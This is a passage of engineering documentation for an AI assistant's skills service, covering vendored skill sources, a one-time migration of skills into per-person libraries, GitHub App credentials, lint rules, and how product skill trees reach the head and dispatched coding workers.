an add or a refresh, the findings of that fetch's text scans do not skip its skills; structural problems still do. Each finding taken
is listed per skill in the source's status, `accepted: [{ name, problems }]` (the lint's own messages, which name the file and never echo the
text found), and the commit says `Trusted:` and names the skills in `Accepted:`. Trust is for one fetch: nothing is stored, a scheduled
refresh never has it (only the person's own call can), and the status of a later refresh without trust still lists what the copies it
kept or landed carry, so the person can see it.

**A vendored skill cannot be edited** through `write`, `edit` or `delete`, by anyone (the answer says to pin or remove the
source); `undo` of a refresh is still the person's.

**Schedule and status.** The service looks every 15 minutes for sources that are due: not fetched for a day, or failed more than an
hour ago (the first look is at start, so a service that restarts often still fetches them). A fetch that fails (network,
a repository that is gone, a ref that does not exist, a timeout of two minutes) leaves the last copy and the source's status says so. The
status (`state`, `at`, `okAt`, the fetched `commit`, `skills`, `removed`, `skipped` with the reasons, `accepted`, `ignored`, `error`) is not
in the working copy: it is `sources.json` beside the learner's state (`<state>/skills/sources.json`), so it never makes the tree
dirty and a restart keeps it.

## The cutover (LOR-920)

Before the libraries, the learner and the owner's tools wrote at the top level of the working copy, the head's skills page wrote personal
skills into the head's database, and the owner's rules and profile were two files of the tenant directory. The skills service moves all of it
into the libraries **once, at its start, before its first scope sync** (`packages/skills/migrate-libraries.mjs`), and tries again every ten minutes
while something transient held a step back (the head's database not up yet, the owner's user id not known yet). Every step is idempotent and
recorded by a marker commit (`Skill-Op: migrate`, `Area: people/<key>`, a `Source:` and the `Skills:` it carried), so a second run finds its own
markers and changes nothing.

1. **The learned skills.** Every top-level skill moves, with `git mv`, into the **owner's** library (the owner is `access.ownerUserId`, else the
   head's user with the owner's email), rewritten to the library format (`voices` kept, `agents: false`, `origin: learned`), in one commit. A skill whose
   name the owner's library, the team or the product already has stays where it is and is reported.
2. **The personal skills of the head's database** (`skills` documents whose `source` is not `deployment`) are **copied** into their author's library:
   every voice of the tenant, `agents: false`, `origin: authored`, the `references/*.md` files carried and any other file listed as not carried, one
   commit per author. The text was written without the library's lint, so only the safety scans and the size ceilings apply (the style rules of
   `Use when` and the em dash are relaxed, as for an external source's skills). A name that clashes with a product, team or existing library
   skill, a name the library cannot hold and text that fails the scans are reported, never overwritten. The pass then checks, per author, that every
   document has its skill in the library (count and names) and records it. A skill the person deleted from the library afterwards is not copied again
   (the marker names it), and each copied document's hash is recorded for the forget step. **The documents are not deleted.**
3. **The tenant's two prompt files.** `profileFile` and `rulesFile` (retired fields, `docs/tenants.md`) become the owner's `rules/profile.md` and
   `rules/rules.md`, each when the owner has none, one marker commit per file. They are de-wrapped (`prompt-dewrap.mjs`) as the render used to do,
   so the voices read the same text, and the safety scans apply but not the em dash rule. A file that cannot be copied (missing, empty, failing a
   scan, over the always-on budget) is named in the status and in `doctor`, and the cutover is not complete until it is.

A crash leaves no half move: at the start of each run, a staged rename of a learned skill into a library is finished (rewritten to the library
format and committed with its marker), and a library file that was written or added but never committed is removed so its step redoes it.

What a run found is `<state>/skills/migration.json`, served on `/status` as `migration` (`complete`, `learned`, `database` per person with
`documents`, `carried`, `clashes`, `refused`, `notCarried`, `missing` and `complete`, `rules`, `retry`). The head's skills page reads each person's
copy through `GET /v1/library/skills` (`databaseCopy.complete`): once a person's copy is complete the head no longer reads their documents.

**Forgetting the database copies** is a separate step the operator takes, never automatic:
`assistant skills forget-database-copies --tenant <id> [--dry-run] [--discard-files]` asks the service
(`POST /v1/migration/forget-database-copies`, the bearer alone) to delete the documents the copy carried, with their files, their sharing entries and
their place in agents' skill lists, for the people whose copy is recorded as complete, and prints what it deletes. Each document is checked again first: its skill must still be in the library and the document unchanged since the copy (the recorded hash), or it is kept and named. A person whose skills left files the
library could not carry is skipped unless `--discard-files` says those files may go. Take a backup of the head's database first
(`assistant backup`): until this command runs, the documents are the way back.

## Running it

- **Service**: the `skills` compose service, MCP on
  `127.0.0.1:8323`, bearer token `SKILLS_API_KEY` from `skills.token` (created on first start,
  0600). `GET /status` on the same token feeds `doctor`.
- **The push is the GitHub App's** (LOR-915). The service has no git credentials of its own: before each git call that talks to the
  remote (clone, `ls-remote`, push, pull) it asks the Settings service for an installation token narrowed to the tenant's `skills.repo`
  with `contents` write (`POST /v1/github/skills-token`, `docs/servers/settings.md`), with its own `SKILLS_API_KEY` as the bearer: the one route that key opens, and no Settings key or signed identity is involved, renewed ten minutes before it expires. The token
  goes to that one git process through its environment and a credential helper on its command line: never into a file, an argument,
  a log or git's config. It needs `features.settings` and the
  app installed on the skills repository; without Settings, or with `ASSISTANT_SKILLS_REMOTE` set, the box's own git credentials
  are used as before. When the token cannot be made, the call is tried without it and the `skills` row of `doctor` shows Settings'
  sentence (for instance, an administrator has to install the app on that repository). A compose install has no other credential, so a service that has no token and no credentials of the box logs git's `could not read Username` on every push and pull, and the `skills` row says what to do: turn on `features.settings` and create the app, or, with Settings on, have an administrator install the app on the skills repository.
- **State**: repo at `~/.local/share/assistant/<tenant>/skills`; learner bookkeeping and its log at
  `~/.local/state/assistant/<tenant>/skills/{learner.json,learner.log.jsonl}`, the cutover's result at `.../skills/migration.json`.
- **`assistant doctor`** proves a real `list_skills` call (signed as the owner of the host, as the other per-person services are probed), the unit active, and (`skills` row) that
  the repo pushes and pulls, the working copy is clean, every voice's agent document exists and the
  last scope write reached it, and the learner runs; that every library parses, that no learned skill is left at the top level of the
  working copy, and that the cutover is complete or names what is not (a skill that could not move or be copied, a head database that
  could not be read, a person whose copy lacks a skill). A push that failed is retried by the
  ten-minute remote sync, not only by the next write.
- **First deploy**: create the token file, `assistant sync --write` (writes each agent's
  `skills_enabled`/`skills_scope`/`skills`), then `assistant up`. The head image must carry the
  hot reload (`docs/fork.md`).

## The product's own skills (LOR-630, LOR-631, LOR-644)

Everything above is one installation's skills of its own. Procedures that any installation needs ship with
the product, in three trees under `skills/` at the root of this repo, each in the layout every reader
already understands (`<tree>/<name>/SKILL.md`, optional flat `references/*.md`):

| Tree | Who reads it | Examples |
| --- | --- | --- |
| `skills/shared` | the head's voices and every dispatched worker | `using-long-term-memory`, `publishing-artifacts`, `handing-browser-to-owner`, `deciding-when-to-ask-owner`, `filing-linear-issues` |
| `skills/head` | the head's voices only | `proposing-transcript-actions`, `researching-with-an-agent` |
| `skills/worker` | a dispatched worker only | `choosing-a-question-channel`, `opening-a-pull-request`, `ui-brief-first`, `ui-design-tokens`, `ui-visual-review`, `independent-reverification`, `moving-work-out-of-the-model`, `speeding-up-slow-ci`, `verifying-on-conflict-dedupe`, `using-leased-keys` |

A skill says which tree it belongs to in its own frontmatter, and may narrow the head's voices:

```yaml
---
name: using-long-term-memory
description: Use when about to recall or retain long-term memory, ...
metadata:
  audience: shared        # equal to the tree it sits in
  voices: [chat]          # optional, head trees only; absent means every voice the tenant lets see them
---
```

The product trees are **neutral**: no person, client, host or path of one installation (the lint refuses
the installation's own names (the owner, a tenant, a brand, a host), a path under a home directory, a machine
path). What is true of one installation lives in its tenant directory (prompts, settings), in a person's library, or in the owner's own corpus. The
words are "the owner", "the installation", "the tenant".

### One lint

`node packages/skills/lint-trees.mjs` (run by `pnpm run check`, and by `packages/skills/lint-trees.test.mjs`
over the committed trees in `pnpm test`) applies the learned-skill gate to every product skill (a `Use when`
trigger, bounded size, no credentials, addresses, em dashes or injection payloads) plus:

- the layout the loaders read: nothing else sits in a tree (a stray file or a group directory is something the
  head ignores without a word);
- frontmatter of `name`, `description` and `metadata` only, `metadata` of `audience` and `voices` only;
- `metadata.audience` equals the tree, and a `worker` skill names no voice;
- one name across the three trees (a library skill, a Claude Code plugin and omp's custom directories all
  resolve by name);
- a `skill://<name>` link resolves to a skill the same reader loads (a worker skill never links a `head` one);
- neutrality, above.

The skills store refuses a write under a name a product tree owns (`reservedNames`), in a library and in the team's skills alike: the
head reads the product's directories first, so such a skill would never be read.

### In the head

Compose bind-mounts the checkout's `skills/` read-only at `/skills-product`, and `librechat.env` lists the
loader's directories in order: `DEPLOYMENT_SKILLS_DIR=/skills-product/shared:/skills-product/head:/skills/team`
(the team's directory last, only with `features.skills`; each person's library is read from `DEPLOYMENT_SKILLS_PEOPLE_DIR=/skills/people`, and the working copy's top level is not
listed: nothing is written there any more). The fork's loader and its 5-second hot reload read
the whole list (`docs/fork.md`, "The deployment-skills hot reload"), so a commit to a product skill in the
checkout `assistant up` ran from reaches the next message with no restart. A name an earlier directory has
wins over a later one.

**Who gets which skills (LOR-696, LOR-920).** The product skills (`shared`, `head`) name no person and are how the assistant behaves, and the
team's skills are written for everyone, so every person's voice gets them; the `skills` section only opens the skills page. A person's own
skills (their library) are resolved for that person alone, whatever their role: another person's are absent from the skills a voice lists,
`read_skill` by name finds nothing, and `/api/skills` hides them. The check is made where the head resolves a run's skills, from the signed-in
person (`docs/multi-user.md`).

Which voice sees a product skill is the same structural scope as a library skill's, computed from the same helper
(`packages/core/skill-trees.mjs`, `headSkillScopes`) and written by `assistant sync --write` and by the skills
service every five minutes into each agent's `skills` allowlist, and within a second of a sync rewriting `agents.json`, so a voice the
sync just created is scoped before the `doctor` that follows it. The tenant's `skillTrees` block sets it:

```yaml
skillTrees:
  head: true          # mount shared + head into the head (default true)
  workers: true       # give dispatched workers shared + worker (default true)
  voices: [chat]      # voices that see the product's skills at all (omitted: every voice; []: none)
```

A skill with no `metadata.voices` goes to every voice in `skillTrees.voices` (omit the key for every voice of the tenant; an empty list means none, so the mount stays but no catalog shows a product skill; use `head: false` to remove the mount); one that names voices goes to
those of them. `head: false` removes the mount, the env line and the allowlist entries.

### In a dispatched worker

A worker gets `shared` and `worker`, derived from the checkout at the moment the run starts (nothing is copied,
so an edited skill is what the next run reads), and nothing is written into the run's worktree (a file there
would show in `git status` and could be committed into somebody's repository). How depends on the harness
(`packages/harness-local/worker-skills.mjs`; `skillTrees.workers: false` turns it off):

| Harness | How the trees arrive |
| --- | --- |
| omp | `omp --mode rpc --config <overlay>`: a settings file staged in the run's tmp directory whose `skills.customDirectories` lists the two trees. omp scans each one level deep, and a custom-directory skill outranks a same-named one from the box's own skill directories. The overlay is a settings layer above the global and the repository's, and an array replaces the one below: a `skills.customDirectories` in the box's or the repo's omp config does not apply to a dispatched omp run (the box's other skill directories do). |
| Claude Code | a local plugin staged in the run's tmp directory (`.claude-plugin/plugin.json` plus a read-only COPY of each skill, files 0444 and directories 0555, never a symlink: the permission policy lets a run write tmp without asking, so a link into the checkout would let a prompt-injected run rewrite the product's skills), passed in `session/new` as `_meta.claudeCode.options.plugins`. Its skills are named `assistant:<name>`. |
| Codex, Gemini | no per-session skills option that stays out of the worktree, so the brief carries a `## Skills` catalog (name, trigger, absolute path of the `SKILL.md`) and says to read the file when a trigger matches. A worker may read anywhere that is not a credential store. |

The supervisor removes what was staged when the run ends (making the read-only copy writable first). The omp and Claude routes were each run end to end
through the Agent Client Protocol client on 2026-10-19 with throwaway skills (the session listed both trees'
skills); the catalog route is covered by `worker-skills.test.mjs`.

A session you start by hand (not dispatched) reads whatever skill directories that agent is configured with. To
give an interactive omp the same trees: `omp config set skills.customDirectories '["<checkout>/skills/shared", "<checkout>/skills/worker"]'`.

### Memory-use rules: one text, layered (LOR-644)

`skills/shared/using-long-term-memory` is the only text of the rules for using long-term memory: the two archives and which one you are in,
when to recall, what triggers a retain, what is worth storing, the lesson form, no credentials, the
memory-or-skill-or-repo-file table. The surfaces layer on it:

- **The head**: for a voice that mounts a memory server, `render-prompt.mjs` puts the skill's body in the prompt
  (recall and retain have to be habits from the first turn, not something to look up) and then a
  `## This installation` heading, under which the tenant's own `prompts/memory.md` has what is specific to it:
  the trigger words in its language, the wording of its confirmations. A voice with no memory
  tools gets neither.
- **A worker**: the brief (`dispatch-issue-prompt.md`, `dispatch-task-prompt.md`) always has a memory section: the session's memory
  tools are its person's archive through a run token, so it says to recall before changing anything and to retain traps,
  constraints and decisions as it goes, and points at the skill. There is no per-repository bank setting.

**`reflect` and `reflect_now` are different things.** `reflect` is the memory tool (Hindsight): it synthesises one
answer across many stored memories. `reflect_now` is the owner's skills tool in the head: it has the skill learner
reflect on the current conversation and decide whether a procedure is worth keeping. One reads and answers from
memory; the other writes skills and touches no memory.

### Moved from the owner's corpus (LOR-631)

| Corpus skill | Decision |
| --- | --- |
| `chrome-profiles` | split: the generic browser-handoff procedure is `shared/handing-browser-to-owner` (with `references/gated-calls.md`, `secrets.md`); the box's profiles, wrapper and broker stay in the corpus under the same name, with a one-line pointer |
| `assistant-escalation` | split into `shared/deciding-when-to-ask-owner`, `worker/choosing-a-question-channel` and `head/proposing-transcript-actions`; original removed |
| `linear-pm` | split: the generic model (issues, projects, labels, plan caps, project updates) is `shared/filing-linear-issues`; this box's workspaces, keys and scripts stay as `linear-pm` |
| `opening-a-pull-request` | moved to `worker/opening-a-pull-request`; the owner's own flow stays as `opening-prs-on-the-owners-repos` |
| `publishing-artifacts` | moved to `shared/publishing-artifacts`, rewritten against the artifacts service (MCP tools, then HTTP API) |
| `ui-brief-first`, `ui-design-tokens`, `ui-visual-review` | moved to `worker/`; the owner's taste profile and the box's tooling stay in the corpus (`applying-owner-ui-taste`, `using-uishot-and-uislop`) |
| `independent-reverification`, `moving-work-out-of-the-model`, `speeding-up-slow-ci`, `verifying-on-conflict-dedupe` | copied to `worker/`, rewritten neutral; the owner's corpus keeps its own copies (LOR-916) |
| `orca-linear` | deleted: Orca is retired |
| `github-board-upkeep`, `product-backlog-planning`, `parallel-backlog-execution` | stay: they are about the owner's own boards and wave workflow |
| everything else in the corpus (infrastructure, Cloudflare, clients, vendored skills) | stays: personal, box-specific or third-party |

## Traps

- **A bad skill file does not break the head, it freezes it.** A duplicate name or an invalid
  frontmatter makes the loader throw, and the hot reload then keeps the previous catalog and logs a
  warning until the directory changes again. The service only writes files the lint passed, so this
  is a hand-edit hazard; `docker logs assistant-librechat | grep deploymentSkills` shows it.
- **Layout is exactly `<dir>/<name>/SKILL.md`.** `<dir>/<group>/<name>/SKILL.md` is silently
  ignored by the loader, and `SKILL.md` is case-sensitive.
- **Scope lives in `metadata.voices`, not beside `name`.** An unrecognised top-level key loads with
  a warning on every reload; `metadata` is a recognised key and loads clean.
- **The agents PATCH route is not used to move a skill's scope.** It snapshots the whole agent
  (hundreds of tool entries) per call; the service sets the one field directly. `sync-agents`
  writes the same list from the same helper, so the two agree.
- **`disable-model-invocation` and `always-apply` are never written.** A skill cannot force itself
  into every turn, and the frontmatter has no `allowed-tools`: a skill cannot grant a tool.
